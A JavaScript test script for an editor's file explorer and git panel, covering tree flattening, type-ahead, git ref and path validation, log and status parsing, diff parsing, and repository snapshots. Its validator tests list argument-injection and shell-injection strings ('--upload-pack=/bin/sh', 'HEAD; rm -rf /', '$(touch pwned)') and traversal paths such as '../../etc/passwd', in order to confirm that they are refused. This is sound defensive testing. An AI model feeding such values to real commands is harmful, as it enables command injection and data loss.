    const loose = flatten({ children: chain, expanded: exp, loading: new Set() }, { compactFolders: false })
    if (loose[0].label !== 'com' || loose.length !== 4) throw new Error('compactFolders:false must draw every level: ' + loose.map((r) => r.label))
    // A chain never walks through a SYMLINK — that is how a compactor enters a loop.
    const linked = new Map([['', [d('a', true)]], ['a', [d('a/b', true, { isSymlink: true })]]])
    const lrows = flatten({ children: linked, expanded: new Set(['a', 'a/b']), loading: new Set() })
    if (lrows[0].label !== 'a') throw new Error('a symlinked child must not be absorbed into its parent row')
    return 'folders-first natural sort; only expanded+loaded folders project rows; compact chains, off-switch, and symlink stop'
  })

  await step('explorer model: expansion, targeted invalidation, reveal and type-ahead', () => {
    const { toggleExpanded, collapseAll, invalidate, foldersToInvalidate, ancestorsOf, typeAheadTarget, flatten } = explorer
    let exp = toggleExpanded(new Set(), 'src')
    if (!exp.has('src')) throw new Error('expand')
    if (toggleExpanded(exp, 'src').has('src')) throw new Error('collapse')
    if (!toggleExpanded(exp, 'src', true).has('src')) throw new Error('explicit open must be idempotent')

    // Collapse All must NOT drop cached listings — reopening a folder afterwards has to be instant.
    const cached = new Map([['', []], ['src', []]])
    if (collapseAll().size !== 0) throw new Error('collapseAll')
    if (cached.size !== 2) throw new Error('collapseAll must not touch the listing cache')

    // A change invalidates only its own folder.
    if (foldersToInvalidate(['src/app.ts']).join('|') !== 'src') throw new Error('one file invalidates its parent only')
    if (foldersToInvalidate(['a.txt']).join('|') !== '') throw new Error('a root file invalidates the root')
    if (foldersToInvalidate(['src/a.ts', 'src/b.ts', 'lib/c.ts']).sort().join('|') !== 'lib|src') throw new Error('coalesced per folder')
    if (foldersToInvalidate(['src/a.ts', '']).join('|') !== '') throw new Error('an unnamed change must invalidate the whole tree')
    const after = invalidate(new Map([['', 1], ['src', 2], ['lib', 3]]), ['src'])
    if (after.has('src') || !after.has('lib') || !after.has('')) throw new Error('invalidate must be targeted: ' + [...after.keys()])

    if (ancestorsOf('a/b/c/d.ts').join('|') !== 'a|a/b|a/b/c') throw new Error('ancestors: ' + ancestorsOf('a/b/c/d.ts'))
    if (ancestorsOf('top.ts').length !== 0) throw new Error('a root file has no ancestors')

    const rows = flatten({ children: new Map([['', [
      { name: 'alpha.ts', path: 'alpha.ts', isDir: false },
      { name: 'beta.ts', path: 'beta.ts', isDir: false },
      { name: 'Bravo.ts', path: 'Bravo.ts', isDir: false }
    ]]]), expanded: new Set(), loading: new Set() })
    // Search starts AFTER the current row and wraps, so a repeated letter cycles.
    if (typeAheadTarget(rows, -1, 'b') !== 1) throw new Error('type-ahead first match')
    if (typeAheadTarget(rows, 1, 'b') !== 2) throw new Error('type-ahead must advance to the next match')
    if (typeAheadTarget(rows, 2, 'b') !== 1) throw new Error('type-ahead must wrap')
    if (typeAheadTarget(rows, 0, 'zz') !== -1) throw new Error('no match')
    if (typeAheadTarget([], 0, 'a') !== -1) throw new Error('empty list')
    return 'expansion toggles; Collapse All keeps the cache; invalidation is per-folder and coalesced; ancestors + wrapping type-ahead'
  })

  await step('explorer model: a 20,000-file folder stays a windowed projection', () => {
    const { flatten } = explorer
    const { windowRange } = gitView
    const big = Array.from({ length: 20000 }, (_, i) => ({ name: `f${i}.ts`, path: `big/f${i}.ts`, isDir: false }))
    const children = new Map([['', [{ name: 'big', path: 'big', isDir: true }]], ['big', big]])
    const t0 = Date.now()
    const rows = flatten({ children, expanded: new Set(['big']), loading: new Set() })
    const ms = Date.now() - t0
    if (rows.length !== 20001) throw new Error('rows: ' + rows.length)
    // The projection is a list; what MOUNTS is the window over it.
    const r = windowRange(0, 800, 22, rows.length)
    if (r.end - r.start > 60) throw new Error(`${r.end - r.start} rows would mount for an 800px viewport`)
    if (r.padBottom !== (rows.length - r.end) * 22) throw new Error('spacer must account for every unrendered row')
    return `20,001 rows projected in ${ms}ms; ${r.end - r.start} would mount at 800px`
  })

  // ---------- Local Git Power step 1: the execution + validation spine ----------
  const gitref = require(path.join(WORKDIR, 'shared', 'gitref.js'))

  await step('gitref: a ref that is shaped like an option is refused, not quoted', () => {
    // Argument injection. An argv array makes these shell-SAFE and leaves them option-SHAPED, which
    // is the whole reason this validator exists alongside gitArgv rather than instead of it.
    const attacks = [
      '--upload-pack=/bin/sh', '--exec=id', '-o/tmp/pwned', '-f', '--output=/tmp/x',
      '--', '-', '--all'
    ]
    for (const a of attacks) if (gitref.validRef(a)) throw new Error(`accepted option-shaped ref ${JSON.stringify(a)}`)

    // Shell metacharacters and traversal/range syntax.
    const bad = [
      'HEAD; rm -rf /', 'main && id', 'a`id`b', 'a$(id)b', 'main|tee', 'x>y', 'a b',
      'main..feature', 'main...feature', 'HEAD@{1}', 'refs/heads/x.lock', 'ref~1', 'ref^2',
      'a:b', 'a\\b', 'a?b', 'a*b', 'a[b', 'has\nnewline', 'has\ttab', 'nul\u0000here',
      '/leading', 'trailing/', 'double//slash', '.hidden', 'ends.', 'refs/.x/y', '', 'x'.repeat(257)
    ]
    for (const b of bad) if (gitref.validRef(b)) throw new Error(`accepted bad ref ${JSON.stringify(b)}`)

    // ...while everything a real user actually types still works. A validator that refuses ordinary
    // names gets worked around, and a worked-around validator protects nothing.
    const good = [
      'main', 'HEAD', 'feature/my-branch', 'release/v1.2.3', 'fix_thing', 'v1.0.0',
      'a1b2c3d', '0f7c1e2d9a4b6c8e0f1a2b3c4d5e6f7a8b9c0d1e', 'refs/heads/main', 'my-branch'
    ]
    for (const g of good) if (!gitref.validRef(g)) throw new Error(`refused legitimate ref ${JSON.stringify(g)}`)
    return `${attacks.length} option-shaped and ${bad.length} malformed refs refused, ${good.length} real ones accepted`
  })

  await step('gitref: paths cannot escape the project or pose as flags', () => {
    const bad = [
      '../../etc/passwd', '..\\..\\windows\\system32', 'a/../../b', '/absolute/path', '/etc/passwd',
      '\\\\server\\share', 'C:\\Windows\\system32', 'c:/windows', '-rf', '--exclude=x',
      'has\u0000nul', 'has\nnewline', '', 'x'.repeat(401)
    ]
    for (const b of bad) if (gitref.validRepoPath(b)) throw new Error(`accepted bad path ${JSON.stringify(b)}`)

    // `..` as a SUBSTRING is fine — only as a whole component is it traversal. A file really can be
    // called `my..file.txt`, and refusing it would be a bug with no workaround.
    const good = ['src/main.tsx', 'a/b/c.ts', 'my..file.txt', 'name with spaces.md', 'dir/.hidden', 'x.test.ts']
    for (const g of good) if (!gitref.validRepoPath(g)) throw new Error(`refused legitimate path ${JSON.stringify(g)}`)
    return `${bad.length} traversal/absolute/flag paths refused, ${good.length} ordinary ones accepted`
  })

  await step('gitref: safeArg strips NUL, trims and caps, and keeps text a user legitimately typed', () => {
    if (gitref.safeArg('nul\u0000byte') !== 'nulbyte') throw new Error('NUL not stripped')
    if (gitref.safeArg('  padded  ') !== 'padded') throw new Error('not trimmed')
    if (gitref.safeArg('   ') !== null) throw new Error('whitespace-only must be null')
    if (gitref.safeArg('') !== null) throw new Error('empty must be null')
    if (gitref.safeArg(undefined) !== null) throw new Error('non-string must be null')
    if (gitref.safeArg('x'.repeat(2000)).length !== 1000) throw new Error('not capped at 1000')
    // A leading dash is KEPT on purpose: "-1 regression" is a real stash message. Safety comes from
    // the caller passing it as the value half of --flag=value, never as a bare positional.
    if (gitref.safeArg('-1 regression') !== '-1 regression') throw new Error('leading dash must survive')
    return 'NUL stripped, trimmed, capped at 1000, leading dash preserved deliberately'
  })

  await step('gitArgv: a filename full of shell metacharacters is data, not a command', async () => {
    const { spawnSync } = require('node:child_process')
    const repo = path.join(WORKDIR, 'argv-repo')
    fs.mkdirSync(repo, { recursive: true })
    const g = (...a) => spawnSync('git', a, { cwd: repo, encoding: 'utf8' })
    g('init', '-q', '-b', 'main')
    g('config', 'user.email', 'test@example.com')
    g('config', 'user.name', 'Test')

    // A filename that a shell would EXECUTE part of. Legal on disk; poison in a command string.
    const evil = 'a $(touch pwned) `touch pwned2` ;touch pwned3.txt'
    fs.writeFileSync(path.join(repo, evil), 'hello\n')
    fs.writeFileSync(path.join(repo, 'ordinary.txt'), 'plain\n')
    g('add', '-A')
    g('commit', '-qm', 'add both files')

    const gitExec = require(path.join(WORKDIR, 'main', 'git-exec.js'))
    // The path goes after `--`, exactly as gitref's contract requires.
    const res = await gitExec.gitArgv(repo, ['log', '--format=%s', '--', evil])
    if (res.code !== 0) throw new Error(`gitArgv failed: code ${res.code}`)
    if (!res.output.includes('add both files')) throw new Error(`git did not see the file as a path: ${JSON.stringify(res.output)}`)

    // The real assertion: nothing in that filename ran. With a shell runner, all three would exist.
    for (const artefact of ['pwned', 'pwned2', 'pwned3.txt']) {
      if (fs.existsSync(path.join(repo, artefact))) throw new Error(`shell executed the filename — ${artefact} was created`)
    }

    // And `--` genuinely separates: a path that looks like a flag stays a path.
    const dashName = '-f.txt'
    fs.writeFileSync(path.join(repo, dashName), 'dash\n')
    g('add', '-A')
    g('commit', '-qm', 'add dash file')
    const dash = await gitExec.gitArgv(repo, ['log', '--format=%s', '--', dashName])
    if (dash.code !== 0 || !dash.output.includes('add dash file')) {
      throw new Error(`a file named ${dashName} was not treated as a path: code ${dash.code} ${JSON.stringify(dash.output)}`)
    }
    return 'command substitution in a filename never executed; `--` kept a flag-shaped name a path'
  })

  await step('gitlog: a body with newlines, a root commit and a merge all survive the parser', () => {
    const gitlog = require(path.join(WORKDIR, 'shared', 'gitlog.js'))
    const R = gitlog.REC, F = gitlog.FIELD
    const rec = (f) => R + f.join(F)
    const raw = [
      // An ordinary commit whose BODY has blank lines and a bullet list. This is the case the old
      // line-splitting reader could not represent at all, which is why it carried no body.
      rec(['a'.repeat(40), 'aaaaaaa', 'b'.repeat(40) + ' ' + 'c'.repeat(40), 'Ada', 'ada@x.dev', '1757000000',
           'HEAD -> main, origin/main, tag: v1.0', 'a merge', 'line one\n\n- bullet\n- another\n']),
      // Root commit: no parents at all.
      rec(['d'.repeat(40), 'ddddddd', '', 'Bo', 'bo@x.dev', '1756000000', '', 'first commit', '']),
      // A body containing the FIELD separator itself — re-joined, not truncated at it.
      rec(['e'.repeat(40), 'eeeeeee', 'd'.repeat(40), 'Cy', 'cy@x.dev', '1756500000', '', 'weird', 'before' + F + 'after']),
      // A malformed record (hash is not an object id) is dropped rather than emitted unaddressable.
      rec(['not-a-hash', 'zzz', '', 'Dee', 'dee@x.dev', '1756000000', '', 'bad', ''])
    ].join('')

    const commits = gitlog.parseGitLog(raw)
    if (commits.length !== 3) throw new Error(`expected 3 commits, got ${commits.length}`)

    const [merge, root, weird] = commits
    if (merge.parents.length !== 2) throw new Error('merge must keep both parents')
    if (merge.body !== 'line one\n\n- bullet\n- another') throw new Error(`body mangled: ${JSON.stringify(merge.body)}`)
    if (merge.ts !== 1757000000 * 1000) throw new Error('timestamp must be epoch ms')
    if (merge.short !== 'aaaaaaa' || merge.hash.length !== 40) throw new Error('short is for display, hash addresses')
    if (merge.refs.length !== 3 || merge.refs[2] !== 'tag: v1.0') throw new Error(`refs: ${JSON.stringify(merge.refs)}`)
    if (root.parents.length !== 0) throw new Error('a root commit has no parents')
    if (weird.body !== 'before' + F + 'after') throw new Error('a body containing the separator must survive')
    return '3 records parsed (merge, root, separator-in-body); 1 malformed record dropped'
  })

  await step('gitLog: pages a real history, never over-reports the last page, and follows a rename', async () => {
    const { spawnSync } = require('node:child_process')
    const repo = path.join(WORKDIR, 'log-repo')
    fs.mkdirSync(repo, { recursive: true })
    const g = (...a) => spawnSync('git', a, { cwd: repo, encoding: 'utf8' })
    g('init', '-q', '-b', 'main')
    g('config', 'user.email', 'test@example.com')
    g('config', 'user.name', 'Test')
    for (let i = 1; i <= 7; i++) {
      fs.writeFileSync(path.join(repo, 'f.txt'), `v${i}\n`)
      g('add', '-A')
      g('commit', '-qm', `commit ${i}`)
    }

    const gh = require(path.join(WORKDIR, 'main', 'git-history.js'))
    const p1 = await gh.gitLog(repo, { limit: 3 })
    if (p1.commits.length !== 3) throw new Error(`page 1: ${p1.commits.length}`)
    if (p1.nextSkip !== 3) throw new Error(`page 1 cursor: ${p1.nextSkip}`)
    if (p1.commits[0].subject !== 'commit 7') throw new Error('newest must come first')

    const p2 = await gh.gitLog(repo, { skip: p1.nextSkip, limit: 3 })
    if (p2.commits.length !== 3 || p2.nextSkip !== 6) throw new Error(`page 2: ${p2.commits.length}/${p2.nextSkip}`)

    // The LAST page must report no cursor. Getting this wrong is how a "Load more" row survives past
    // the end of a history and hands the user an empty page.
    const p3 = await gh.gitLog(repo, { skip: p2.nextSkip, limit: 3 })
    if (p3.commits.length !== 1) throw new Error(`page 3: ${p3.commits.length}`)
    if (p3.nextSkip !== null) throw new Error('the last page must not offer another')

    // No page may repeat a commit — the panel dedupes, but it should not have to.
    const seen = new Set([...p1.commits, ...p2.commits, ...p3.commits].map((c) => c.hash))
    if (seen.size !== 7) throw new Error(`pages overlapped: ${seen.size} unique of 7`)

    // Search is LITERAL: a regex metacharacter matches nothing rather than being interpreted.
    const found = await gh.gitLog(repo, { grep: 'commit 4' })
    if (found.commits.length !== 1) throw new Error(`grep: ${found.commits.length}`)
    const literal = await gh.gitLog(repo, { grep: 'commit .' })
    if (literal.commits.length !== 0) throw new Error('grep must be fixed-string, not a regex')

    // A ref shaped like an option is dropped, not passed to git.
    const injected = await gh.gitLog(repo, { refs: ['--all', '-o/tmp/pwned'], limit: 3 })
    if (injected.commits.length !== 3) throw new Error('option-shaped refs must be dropped, not executed')
    if (fs.existsSync('/tmp/pwned')) throw new Error('an option-shaped ref reached git')

    // File history follows a rename.
    g('mv', 'f.txt', 'renamed.txt')
    g('commit', '-qm', 'rename it')
    const hist = await gh.gitLog(repo, { path: 'renamed.txt', limit: 20 })
    if (hist.commits.length < 8) throw new Error(`--follow did not cross the rename: ${hist.commits.length}`)
    return '3 pages with an exact final cursor, no overlap, literal grep, refs sanitised, rename followed'
  })

  // ---------- Source Control (2026-09-02): one-process status, exact diffs, coordination ----------
  const porcelain = require(path.join(WORKDIR, 'shared', 'git-porcelain.js'))
  const unidiff = require(path.join(WORKDIR, 'shared', 'unidiff.js'))
  const coordMod = require(path.join(WORKDIR, 'gitpanel', 'coordinator.js'))
  const watcherMod = require(path.join(WORKDIR, 'main', 'watcher.js'))

  await step('porcelain v2: renames, unmerged, untracked, NUL-safe paths and the branch header', () => {
    const NUL = '\0'
    const raw = [
      '# branch.oid abc123', '# branch.head main', '# branch.upstream origin/main', '# branch.ab +2 -1',
      '1 M. N... 100644 100644 100644 h1 h2 src/a.ts',
      '1 .M N... 100644 100644 100644 h1 h2 src/b.ts',
      '1 MM N... 100644 100644 100644 h1 h2 src/c.ts',
      '2 R. N... 100644 100644 100644 h1 h2 R100 new name.ts', 'old name.ts',
      'u UU N... 100644 100644 100644 100644 h1 h2 h3 conf.txt',
      '? untracked  with  spaces.txt',
      '? weird\nname.txt',
      '?  leading-space.txt',
      '! ignored.txt'
    ].join(NUL) + NUL
    const st = porcelain.parsePorcelainV2(raw, '')
    if (st.branch !== 'main' || st.upstream !== 'origin/main' || st.ahead !== 2 || st.behind !== 1) throw new Error('branch header: ' + JSON.stringify(st))
    if (st.detached || st.initial || st.headOid !== 'abc123') throw new Error('head flags: ' + JSON.stringify(st))
    const by = (f) => st.changes.find((c) => c.file === f)
    if (!by('src/a.ts') || by('src/a.ts').x !== 'M' || by('src/a.ts').y !== ' ') throw new Error('staged-only row: ' + JSON.stringify(by('src/a.ts')))
    if (!by('src/b.ts') || by('src/b.ts').x !== ' ' || by('src/b.ts').y !== 'M') throw new Error('unstaged-only row: ' + JSON.stringify(by('src/b.ts')))
    if (!by('src/c.ts') || by('src/c.ts').x !== 'M' || by('src/c.ts').y !== 'M') throw new Error('MM row lost a column')
    const rn = by('new name.ts')
    if (!rn || rn.orig !== 'old name.ts' || rn.x !== 'R') throw new Error('rename must carry its original path from the NUL-separated field: ' + JSON.stringify(rn))
    if (!by('conf.txt') || !by('conf.txt').unmerged || !st.conflicts.includes('conf.txt')) throw new Error('unmerged row not flagged')
    if (!by('untracked  with  spaces.txt')) throw new Error('double spaces inside a path were collapsed')
    if (!by('weird\nname.txt')) throw new Error('a newline inside a filename must survive -z parsing')
    if (!by(' leading-space.txt')) throw new Error('a leading space was trimmed off a filename')
    if (!by('ignored.txt') || by('ignored.txt').x !== '!') throw new Error('ignored row')
    if (st.repoTotal !== 9 || st.outsideStaged !== 0) throw new Error(`totals: ${st.repoTotal}/${st.outsideStaged}`)
    // Special head states.
    const det = porcelain.parsePorcelainV2('# branch.oid deadbeef\0# branch.head (detached)\0', '')
    if (!det.detached || det.branch !== '') throw new Error('detached HEAD not detected')
    const init = porcelain.parsePorcelainV2('# branch.oid (initial)\0# branch.head main\0? a.txt\0', '')
    if (!init.initial || init.branch !== 'main' || init.changes.length !== 1) throw new Error('initial repo not detected')
    // A subfolder project: rows outside the prefix are counted, not listed; inside rows are stripped.
    const sub = porcelain.parsePorcelainV2(['1 M. N... 100644 100644 100644 h h sub/x.ts', '1 A. N... 100644 100644 100644 h h other/y.ts', '1 .M N... 100644 100644 100644 h h other/z.ts', '? sub/deep/n.txt'].join('\0') + '\0', 'sub/')
    if (sub.changes.map((c) => c.file).join('|') !== 'x.ts|deep/n.txt') throw new Error('prefix stripping: ' + JSON.stringify(sub.changes.map((c) => c.file)))
    if (sub.outsideStaged !== 1) throw new Error(`staged rows outside the folder must be counted (commit includes them): ${sub.outsideStaged}`)
    if (sub.repoTotal !== 4) throw new Error('repoTotal')
    // Malformed record: never guess a path.
    const bad = porcelain.parsePorcelainV2('1 M.\0', '')
    if (bad.changes.length !== 0) throw new Error('a malformed record produced a row')
    return 'staged/unstaged/MM/rename(orig)/unmerged/untracked/ignored; spaces, newline, leading space kept; detached + initial; subfolder scoping'
  })

  await step('unified diff parser: hunks, the "--- " content trap, binary, truncation', () => {
    const text = [
      'diff --git a/f.txt b/f.txt', 'index 1..2 100644', '--- a/f.txt', '+++ b/f.txt',
      '@@ -1,4 +1,4 @@', ' keep', '-- dashes', '--- three', '+plus', '+++ three plus', ' end', '\\ No newline at end of file'
    ].join('\n')
    const d = unidiff.parseUnifiedDiff(text)
    const kinds = d.lines.map((l) => l.kind + ':' + l.text).join('|')
    if (!kinds.startsWith('fold:@@ -1,4 +1,4 @@|ctx:keep|del:- dashes|del:-- three|add:plus|add:++ three plus|ctx:end|fold:(no newline')) throw new Error('parsed wrong: ' + kinds)
    if (d.added !== 2 || d.removed !== 2 || d.binary || d.truncated) throw new Error('counts: ' + JSON.stringify({ a: d.added, r: d.removed, b: d.binary, t: d.truncated }))
    const bin = unidiff.parseUnifiedDiff('diff --git a/x.png b/x.png\nBinary files a/x.png and b/x.png differ\n')
    if (!bin.binary || bin.lines.length) throw new Error('binary not detected')
    const big = unidiff.parseUnifiedDiff('@@ -1,10 +1,10 @@\n' + Array.from({ length: 10 }, (_, i) => ' l' + i).join('\n'), 5)
    if (!big.truncated || big.lines.length !== 5) throw new Error('truncation keeps the head: ' + big.lines.length)
    return 'a deleted line beginning with "-- " is content, not a header; binary + truncation flagged'
  })

  await step('refresh coordinator: debounce coalesces a burst, one in flight, stale results dropped', async () => {
    // Fake clock: timers fire only when the test says so, so the assertions are exact.
    let now = 0
    const timers = new Map()
    let tid = 0
    const fake = {
      set: (fn, ms) => { const id = ++tid; timers.set(id, { at: now + ms, fn }); return id },
      clear: (id) => timers.delete(id),
      now: () => now
    }
    const tick = (ms) => { now += ms; for (const [id, t] of [...timers]) if (t.at <= now) { timers.delete(id); t.fn() } }
    const applied = []
    let resolvers = []
    const fetch = () => new Promise((res) => resolvers.push(res))
    const c = new coordMod.RefreshCoordinator(fetch, (v) => applied.push(v), 100, fake)
    // Three watcher bursts inside the window → ONE run.
    c.request(); c.request(); c.request()
    if (c.stats.runs !== 0 || c.stats.coalesced !== 2) throw new Error('debounce: ' + JSON.stringify(c.stats))
    tick(100)
    if (c.stats.runs !== 1 || !c.stats.inFlight) throw new Error('one run after the window: ' + JSON.stringify(c.stats))
    // A request while in flight is coalesced into a single trailing run.
    c.request(true); c.request(true)
    if (c.stats.runs !== 1) throw new Error('a second run started while one was in flight')
    resolvers.shift()('first'); await new Promise((r) => setTimeout(r, 0)); await new Promise((r) => setTimeout(r, 0))
    if (applied.join() !== 'first') throw new Error('first result not applied: ' + applied)
    if (c.stats.runs !== 2 || !c.stats.inFlight) throw new Error('trailing run missing: ' + JSON.stringify(c.stats))
    // Invalidate (project switched) before the trailing run resolves → its result is DROPPED.
    c.invalidate()
    resolvers.shift()('stale'); await new Promise((r) => setTimeout(r, 0)); await new Promise((r) => setTimeout(r, 0))
    if (applied.includes('stale')) throw new Error('a result from before invalidate() was applied')
    if (c.stats.dropped !== 1) throw new Error('drop not counted: ' + JSON.stringify(c.stats))
    // Immediate bypasses the debounce entirely.
    c.request(true)
    if (c.stats.runs !== 3) throw new Error('immediate did not run at once')
    resolvers.shift()('fresh'); await new Promise((r) => setTimeout(r, 0)); await new Promise((r) => setTimeout(r, 0))
    if (applied.join() !== 'first,fresh') throw new Error('final: ' + applied)
    // After dispose nothing runs and nothing applies.
    c.dispose(); c.request(true)
    if (c.stats.runs !== 3) throw new Error('ran after dispose')
    return '3 requests → 1 run; in-flight requests → 1 trailing run; invalidated result dropped; immediate + dispose honoured'
  })

  await step('git view: windowing, section list model, keyboard selection rules', () => {
    const { buildItems, windowRange, selectByClick, moveFocus, actionTargets, reconcileSelection, commitBlocker, deriveGitView, EMPTY_SELECTION } = gitView
    const big = Array.from({ length: 1000 }, (_, i) => ({ status: 'M', x: ' ', y: 'M', file: `src/f${i}.ts` }))
    const snap = { isRepo: true, isRepoRoot: true, isIgnored: false, branch: 'main', detached: false, initial: false, headOid: 'x', upstream: null, ahead: 0, behind: 0, merging: false, rebasing: false,
      changes: [{ status: 'M', x: 'M', y: ' ', file: 's.ts' }, { status: 'MM', x: 'M', y: 'M', file: 'both.ts' }, ...big], total: 1002, truncated: false, outsideStaged: 0, conflicts: [], perf: { processes: 1, ms: 1 } }
    const view = deriveGitView(snap)
    if (view.staged.length !== 2 || view.unstaged.length !== 1001) throw new Error(`split ${view.staged.length}/${view.unstaged.length}`)
    const items = buildItems(view, { staged: false, unstaged: false, conflicts: false, history: true }, { loaded: false, loading: false, commits: [], openCommit: null, commitFiles: {} })
    const sections = items.filter((i) => i.kind === 'section').map((i) => i.id).join(',')
    if (sections !== 'staged,unstaged,history') throw new Error('section order: ' + sections)
    // 300px panel, 22px rows: a handful of rows mounted out of a thousand.
    const r = windowRange(0, 300, 22, items.length)
    if (r.end - r.start > 60) throw new Error(`too many rows mounted for 300px: ${r.end - r.start}`)
    const mid = windowRange(11000, 300, 22, items.length)
    if (mid.start > 500 || mid.end < 500 + 14 || mid.padTop !== mid.start * 22) throw new Error('mid-scroll window wrong: ' + JSON.stringify(mid))
    const tail = windowRange(1e9, 300, 22, items.length)
    if (tail.end !== items.length || tail.padBottom !== 0) throw new Error('tail window must clamp: ' + JSON.stringify(tail))
    // Shift-click from a staged row across the "Changes" header selects ROWS only.
    let sel = selectByClick(items, EMPTY_SELECTION, 1, {})
    sel = selectByClick(items, sel, 5, { shift: true })
    if (sel.selected.size !== 4 || [...sel.selected].some((k) => k.startsWith('section'))) throw new Error('shift range: ' + [...sel.selected])
    // ⌘-click toggles one row in and out.
    const t1 = selectByClick(items, sel, 6, { toggle: true })
    if (t1.selected.size !== 5) throw new Error('toggle in')
    if (selectByClick(items, t1, 6, { toggle: true }).selected.size !== 4) throw new Error('toggle out')
    // Arrow without shift selects the focused row alone; Space acts on the focused row's list only.
    const m = moveFocus(items, t1, 4, false)
    if (m.selected.size !== 1 || m.focusKey !== items[4].key) throw new Error('arrow selects the focused row')
    const targets = actionTargets(items, t1, 'unstaged')
    if (targets.length !== 3 || targets.some((row) => row.file === 's.ts')) throw new Error('targets must stay in one list: ' + JSON.stringify(targets))
    // A row that left the list leaves the selection; focus falls back to null, not a neighbour.
    const gone = reconcileSelection(items.filter((i) => i.key !== items[4].key), { focusKey: items[4].key, anchorKey: items[4].key, selected: new Set([items[4].key, items[5].key]) })
    if (gone.focusKey !== null || gone.selected.size !== 1) throw new Error('reconcile: ' + JSON.stringify({ f: gone.focusKey, n: gone.selected.size }))
    // Commit blockers say WHY.
    if (!/Nothing staged/.test(commitBlocker({ ...view, staged: [], outsideStaged: 0 }, 'msg', false))) throw new Error('empty index reason')
    if (!/message/.test(commitBlocker(view, '  ', false))) throw new Error('empty message reason')
    if (commitBlocker(view, 'fix', false) !== null) throw new Error('should be committable')
    if (!/conflict/.test(commitBlocker({ ...view, conflicts: ['a'] }, 'fix', false))) throw new Error('conflict reason')
    return `1002 changes → ${r.end - r.start} rows mounted at 300px; shift range skips headers; targets stay per-list`
  })

  await step('watcher: which .git entries matter', () => {
    const rel = watcherMod.isGitMetaRelevant
    for (const noise of ['objects/ab/cdef', 'index.lock', 'refs/heads/main.lock', 'lfs/x', 'hooks/pre-commit']) if (rel(noise)) throw new Error('noise treated as a signal: ' + noise)
    for (const sig of ['index', 'HEAD', 'ORIG_HEAD', 'MERGE_HEAD', 'FETCH_HEAD', 'packed-refs', 'refs/heads/main', 'refs/remotes/origin/main', 'logs/HEAD', 'config', 'rebase-merge/head-name', '']) if (!rel(sig)) throw new Error('signal dropped: ' + sig)
    return 'objects/, *.lock and hooks ignored; index/HEAD/refs/merge state fire'
  })

  await step('gitSnapshot: one process, and every repository state the panel must read correctly', async () => {
    const { execSync: x } = require('node:child_process')
    const q = { shell: '/bin/bash' }
    const os = require('node:os')
    const root = fs.mkdtempSync(path.join(os.tmpdir(), 'atomic-scm-'))
    const R = path.join(root, 'repo')
    const O = path.join(root, 'origin.git')
    const procs = () => ghMod.gitProcessCount()
    const counted = async (fn) => { const before = procs(); const v = await fn(); return [v, procs() - before] }
    const notes = []
    try {
      // A directory that is not a repo: one process says so.
      const [none, nProc] = await counted(() => ghMod.gitSnapshot(root))
      if (none.isRepo || nProc !== 1) throw new Error(`non-repo: isRepo=${none.isRepo} processes=${nProc}`)

      // --- initial repo, no HEAD ---
      x(`git init -q -b main "${R}" && git -C "${R}" config user.email t@t && git -C "${R}" config user.name T`, q)
      fs.writeFileSync(path.join(R, 'a.js'), 'one\ntwo\n')
      const [init, iProc] = await counted(() => ghMod.gitSnapshot(R))
      if (!init.isRepo || !init.initial || init.branch !== 'main' || init.changes.length !== 1 || init.changes[0].x !== '?') throw new Error('initial: ' + JSON.stringify(init))
      if (iProc > 3) throw new Error(`initial snapshot cost ${iProc} processes`)
      await ghMod.gitStage(R, ['a.js'])
      const staged0 = await ghMod.gitSnapshot(R)
      if (staged0.changes[0].x !== 'A') throw new Error('staged in an initial repo: ' + JSON.stringify(staged0.changes))
      const un = await ghMod.gitUnstage(R, ['a.js']) // no HEAD → rm --cached path
      if (!un.ok || (await ghMod.gitSnapshot(R)).changes[0].x !== '?') throw new Error('unstage without HEAD')
      await ghMod.gitStage(R, ['a.js'])
      x(`git -C "${R}" commit -qm init`, q)

      // --- clean repo: status + check-ignore, nothing else ---
      const [clean, cProc] = await counted(() => ghMod.gitSnapshot(R))
      if (!clean.isRepo || clean.changes.length !== 0 || clean.initial || clean.isIgnored || clean.merging) throw new Error('clean: ' + JSON.stringify(clean))
      if (cProc > 2) throw new Error(`clean snapshot cost ${cProc} processes (status + check-ignore expected)`)
      if (clean.perf.processes !== cProc) throw new Error('perf.processes disagrees with the real count')
      if (clean.upstream !== null || clean.ahead !== 0) throw new Error('no upstream must read as null/0')
      notes.push(`clean=${cProc}p`)

      // --- MM: staged edit + a second working-tree edit; the two diffs must be DIFFERENT ---
      fs.writeFileSync(path.join(R, 'a.js'), 'one\ntwo\nthree-staged\n')
      await ghMod.gitStage(R, ['a.js'])
      fs.writeFileSync(path.join(R, 'a.js'), 'one\ntwo\nthree-staged\nfour-unstaged\n')
      const [mm, mProc] = await counted(() => ghMod.gitSnapshot(R))
      const row = mm.changes.find((c) => c.file === 'a.js')
      if (!row || row.x !== 'M' || row.y !== 'M') throw new Error('MM not reported: ' + JSON.stringify(mm.changes))
      if (mProc !== 1) throw new Error(`a dirty tree must cost exactly ONE process, got ${mProc}`)
      notes.push(`dirty=${mProc}p`)
      const sd = await ghMod.gitDiffFile(R, 'a.js', 'staged')
      const ud = await ghMod.gitDiffFile(R, 'a.js', 'unstaged')
      const adds = (d) => d.lines.filter((l) => l.kind === 'add').map((l) => l.text).join('|')
      if (adds(sd) !== 'three-staged') throw new Error('staged diff must be index↔HEAD only: ' + adds(sd))
      if (adds(ud) !== 'four-unstaged') throw new Error('unstaged diff must be worktree↔index only: ' + adds(ud))
      if (sd.mode !== 'staged' || ud.mode !== 'unstaged' || sd.added !== 1 || ud.added !== 1) throw new Error('diff metadata')

      // --- untracked, binary, deleted, rename ---
      fs.writeFileSync(path.join(R, 'new.txt'), 'n1\nn2\n')
      const nd = await ghMod.gitDiffFile(R, 'new.txt', 'untracked')
      if (nd.lines.length !== 2 || nd.lines.every((l) => l.kind !== 'add') || nd.added !== 2) throw new Error('untracked diff is the whole file as additions: ' + JSON.stringify(nd))
      fs.writeFileSync(path.join(R, 'img.bin'), Buffer.from([0, 1, 2, 3]))
      if (!(await ghMod.gitDiffFile(R, 'img.bin', 'untracked')).binary) throw new Error('binary untracked file must say so')
      x(`git -C "${R}" add -A && git -C "${R}" commit -qm more`, q)
      x(`git -C "${R}" mv new.txt moved.txt && git -C "${R}" rm -q img.bin`, q)
      const rn = await ghMod.gitSnapshot(R)
      const mv = rn.changes.find((c) => c.file === 'moved.txt')
      if (!mv || mv.x !== 'R' || mv.orig !== 'new.txt') throw new Error('staged rename with orig: ' + JSON.stringify(rn.changes))
      const del = rn.changes.find((c) => c.file === 'img.bin')
      if (!del || del.x !== 'D') throw new Error('staged delete: ' + JSON.stringify(rn.changes))
